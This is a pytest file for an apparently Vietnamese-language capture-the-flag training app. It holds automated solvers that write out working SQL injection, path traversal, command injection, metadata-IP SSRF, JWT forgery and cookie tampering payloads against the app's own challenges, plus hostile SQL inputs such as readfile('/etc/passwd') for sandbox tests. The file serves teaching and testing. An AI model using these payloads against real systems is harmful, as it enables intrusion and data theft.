"""CTF: mỗi bài giải được đúng theo gợi ý, cờ riêng cho từng người và không lộ; mã có sẵn của bài vá thật sự có lỗi."""
import base64
import collections
import hashlib
import hmac
import html
import json
import math
import re
from pathlib import Path

import pytest

import tai_khoan
from app import app
from thuat_toan import DANH_MUC, ctf
from thuat_toan.bai_tap import BAI_TAP, bo_test, chay_loi_giai
from thuat_toan.ctf import CTF, _b64
from thuat_toan.dich import _VIET, dich

GOC = Path(__file__).parents[1]
co_trong = lambda s: re.search(r"CTF\{[\w.]+\}", s)[0]


def nhat_ky(tep, _):
    dong = [re.search(r"(Failed|Accepted) password for (\w+) from (\S+)", d).groups() for d in tep["auth.log"].split("\n")]
    sai = collections.Counter(ip for k, _, ip in dong if k == "Failed")
    (ten, ip), = [(u, ip) for k, u, ip in dong if k == "Accepted" and sai[ip] > 4]
    return f"CTF{{{ip}_{ten}}}"


def beacon(tep, _):
    luc = collections.defaultdict(list)
    for d in tep["conn.log"].split("\n")[1:]:
        t, a, b, _ = d.split()
        luc[a, b].append(sum(int(x) * y for x, y in zip(t.split(":"), (3600, 60, 1))))
    deu = [c for c, t in luc.items() if len(t) > 9 and max(y - x for x, y in zip(t, t[1:])) - min(y - x for x, y in zip(t, t[1:])) < 9]
    (a, b), = deu
    return f"CTF{{{a}_{b}}}"


def goi_tin(tep, _):
    goi = bytes.fromhex("".join(d[6:53] for d in tep["goi_tin.hex"].split("\n")))
    return base64.b64decode(re.search(rb"Basic (\S+)", goi)[1]).decode().split(":")[1]


def anh(tep, _):
    bit = "".join(str(int(x) % 2) for x in tep["diem_anh.txt"].split())
    return bytes(int(bit[i:i + 8], 2) for i in range(0, len(bit) // 8 * 8, 8)).split(b"\0")[0].decode()


def bam(tep, _):
    can = tep["bam.txt"].split()[1]
    return next(f"CTF{{{t}{i:02}}}" for t in tep["tu_dien.txt"].split() for i in range(100) if hashlib.md5(f"{t}{i:02}".encode()).hexdigest() == can)


def rsa(tep, _):
    n, e, c = (int(d.split(" = ")[1]) for d in tep["rsa.txt"].split("\n"))
    p = next(i for i in range(3, math.isqrt(n) + 1, 2) if n % i == 0)
    return f"CTF{{{pow(c, pow(e, -1, (p - 1) * (n // p - 1)), n)}}}"


def jwt(tep, thu):
    than, ky = tep["token.txt"].rsplit(".", 1)
    khoa = next(t for t in tep["tu_dien.txt"].split() if _b64(hmac.new(t.encode(), than.encode(), hashlib.sha256).digest()) == ky)
    moi = than.split(".")[0] + "." + _b64('{"user": "x", "role": "admin"}')
    return thu(moi + "." + _b64(hmac.new(khoa.encode(), moi.encode(), hashlib.sha256).digest()))


def tim_hang(_, thu):
    bang = re.search(r"kho_\w+", thu("x' UNION SELECT name, sql FROM sqlite_master --"))[0]
    return thu(f"x' UNION SELECT khoa, gia_tri FROM {bang} --")


def goi_trao(tep, _):
    cu, moi = ({d.split()[0]: d.split()[1:] for d in tep[f"lock_{x}.txt"].split("\n")} for x in ("old", "new"))
    (ten,), = [[t] for t in cu if cu[t][0] == moi[t][0] and cu[t][1] != moi[t][1]]
    return f"CTF{{{ten}_{moi[ten][1][5:13]}}}"


def phien_trom(tep, _):
    bay = {frozenset(d.split()[:2]): int(d.split()[2]) for d in tep["flight_hours.txt"].split("\n")}
    phien = collections.defaultdict(list)
    for d in tep["session.log"].split("\n")[1:]:
        t, s, u, x, noi = d.split()
        phien[s].append((sum(int(a) * b for a, b in zip(t.split(":"), (3600, 60, 1))), u, x, noi))
    la = {(b[1], b[2]) for ds in phien.values() for a in ds for b in ds if a[3] in ("HAN", "SGN") and a[3] != b[3] and abs(b[0] - a[0]) < bay[frozenset((a[3], b[3]))] * 3600}
    (ten, ip), = la
    return f"CTF{{{ten}_{ip}}}"


def tro_ly(_, thu):
    return base64.b64decode(thu("@base64 " + re.search(r"note_\d+\.txt", thu("hi @list"))[0]).split()[1]).decode()


GIAI = {
    "goi_trao": goi_trao, "phien_trom": phien_trom, "tro_ly": tro_ly,
    "hong_mo": lambda _, thu: thu("x"), "oauth": lambda _, thu: thu("https://lop.example.may-ban.example/"),
    "nhat_ky": nhat_ky, "beacon": beacon, "goi_tin": goi_tin, "anh": anh, "bam": bam, "rsa": rsa, "jwt": jwt, "tim_hang": tim_hang,
    "nhieu_lop": lambda t, _: base64.b64decode(bytes.fromhex(t["tin.txt"])).decode()[::-1],
    "xor": lambda t, _: next(s for k in range(256) if "CTF{" in (s := bytes(b ^ k for b in bytes.fromhex(t["ma.hex"])).decode("latin1"))),
    "dang_nhap": lambda _, thu: thu("admin' --"),
    "doc_tep": lambda _, thu: thu("....//....//....//etc/co.txt"),
    "cookie": lambda t, thu: thu(_b64(json.dumps({**json.loads(base64.urlsafe_b64decode(t["cookie.txt"] + "==")), "role": "admin"}))),
    "hoa_don": lambda t, thu: next(s for i in range(-12, 13) if "CTF" in (s := thu(str(int(t["hoa_don.txt"].split("=")[1]) + i)))),
    "ping": lambda _, thu: thu("x | cat " + re.search(r"co_\d+\.txt", thu("x | ls"))[0]),
    "ssrf": lambda _, thu: thu("http://2852039166/flag"),
}


@pytest.mark.parametrize("khoa", CTF)
def test_giai_duoc_va_co_rieng(khoa):
    co = set()
    for hat in map(str, range(25)):
        d = ctf.du_lieu(khoa, hat)
        assert co_trong(GIAI[khoa[4:]](dict(d["tep"]), lambda s: ctf.thu(khoa, hat, s))) == d["co"], hat
        assert ctf.dung_co(khoa, hat, f" {d['co']}\n") and not ctf.dung_co(khoa, hat, "CTF{sai}")
        if khoa not in ("ctf_nhieu_lop", "ctf_goi_tin"):
            assert d["co"] not in str(d["tep"])
        co.add(d["co"])
    assert len(co) > 20


@pytest.mark.parametrize("nhap", ["", "'", "\0", "\"", "a" * 5000, "\ud800".encode("utf-8", "replace").decode(), "' OR 1=1 --", "[" * 499, "https://lop.example[", "@read", "@base64 x", "..", "http://[", "http://[::1", "|", "||", "| |", "| cat", "....", "e30", "e30.e30.e30", "٣"])
def test_dau_vao_la_khong_lam_hong(nhap):
    for khoa, bai in CTF.items():
        if bai["thu"]:
            assert isinstance(ctf.thu(khoa, "1", nhap), str)


@pytest.mark.parametrize("nhap", [
    "'; DROP TABLE hang --", "' UNION SELECT load_extension('x'), 1 --", "' UNION SELECT hex(randomblob(99999999)), 1 --", "' UNION SELECT readfile('/etc/passwd'), 1 --",
    "' UNION SELECT * FROM pragma_database_list --", "' UNION SELECT zeroblob(900000000), 1 --",
    "' AND 1 IN (WITH RECURSIVE t(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM t) SELECT x FROM t) --",
    "' AND (SELECT count(*) FROM hang a, hang b, hang c, hang d, hang e, hang f, hang g, hang h, hang i, hang j, hang k, hang l, hang m, hang n) --"])
def test_sql_chi_doc_va_co_han_muc(nhap):
    ra = ctf.thu("ctf_tim_hang", "1", nhap)
    assert "error" in ra and "ban phim" not in ra


def test_trang_va_api():
    c = app.test_client()
    ds = c.get("/ctf").text
    assert all(f'href="/ctf/{k}"' in ds for k in CTF) and 'href="/bai-tap/va_xss"' in ds
    r = c.get("/ctf/ctf_dang_nhap")
    assert r.headers["Cache-Control"] == "no-store"
    ra = c.post("/api/ctf/ctf_dang_nhap/thu", json={"nhap": "admin' --"}).json["ra"]
    kq = c.post("/api/ctf/ctf_dang_nhap/co", json={"nhap": co_trong(ra)}).json
    assert kq["dung"] and kq["giai"] == CTF["ctf_dang_nhap"]["giai"]
    assert c.post("/api/ctf/ctf_dang_nhap/co", json={"nhap": "x"}).json == {"dung": False}
    assert app.test_client().post("/api/ctf/ctf_dang_nhap/co", json={"nhap": co_trong(ra)}).json == {"dung": False}     # cờ của người khác
    assert c.post("/api/ctf/ctf_dang_nhap/co", data='{"nhap": "\\ud800"}', content_type="application/json").json == {"dung": False}
    assert [c.post(f"/api/ctf/{u}", json={"nhap": "x"}).status_code for u in ("khong_co/co", "ctf_xor/thu", "ctf_xor/khac")] == [404] * 3
    assert [c.post("/api/ctf/ctf_xor/co", json=j).status_code for j in ([], {}, {"nhap": 1})] == [400] * 3
    assert c.get("/ctf/khong_co").status_code == 404


@pytest.mark.parametrize("khoa", CTF)
def test_lien_ket_va_ban_tieng_anh(khoa):
    c, bai = app.test_client(), CTF[khoa]
    assert bai["bai"] in DANH_MUC and (bai["va"] is None or bai["va"] in BAI_TAP)
    assert f'href="/ctf/{khoa}"' in c.get(f"/thuat-toan?algo={bai['bai']}&lang=vi").text
    vi = html.unescape(c.get(f"/ctf/{khoa}?lang=vi").text)
    assert bai["de"] in vi and bai["giai"] not in vi and f"algo={bai['bai']}" in vi
    r = c.post(f"/api/ctf/{khoa}/co", json={"nhap": "x"}, query_string={"lang": "en"})
    assert r.json == {"dung": False}
    trang = re.sub(r"(?s)<(?:script|style|a [^>]*hreflang).*?</(?:script|style|a)>", "", c.get(f"/ctf/{khoa}?lang=en").text)
    assert [d for d in html.unescape(re.sub(r"<[^>]+>", "\n", trang)).split("\n") if _VIET.search(d) and "Vũ Duy Khánh" not in d] == []
    assert not _VIET.search(dich(bai["giai"], "en"))


def test_luu_duoc_tien_trinh_ctf():
    assert not set(CTF) & (set(BAI_TAP) | set(DANH_MUC)) and set(CTF) <= set(tai_khoan.MUC)


@pytest.mark.parametrize("khoa", [k for k in BAI_TAP if k.startswith("va_")])
def test_ma_co_san_cua_bai_va_that_su_co_loi(khoa, monkeypatch):
    test = bo_test(khoa, 1)["tests"]
    monkeypatch.setitem(BAI_TAP[khoa], "loi_giai", BAI_TAP[khoa]["ma_dau"])
    def chay(v):
        try:
            return chay_loi_giai(khoa, v)
        except Exception as e:
            return repr(e)
    ra = [chay(t["vao"]) == t["ra"] for t in test]
    assert not all(ra) and any(ra)                     # có lỗ hổng, nhưng vẫn chạy được với dữ liệu bình thường
    assert "Khôi phục mã ban đầu" in app.test_client().get(f"/bai-tap/{khoa}?lang=vi").text
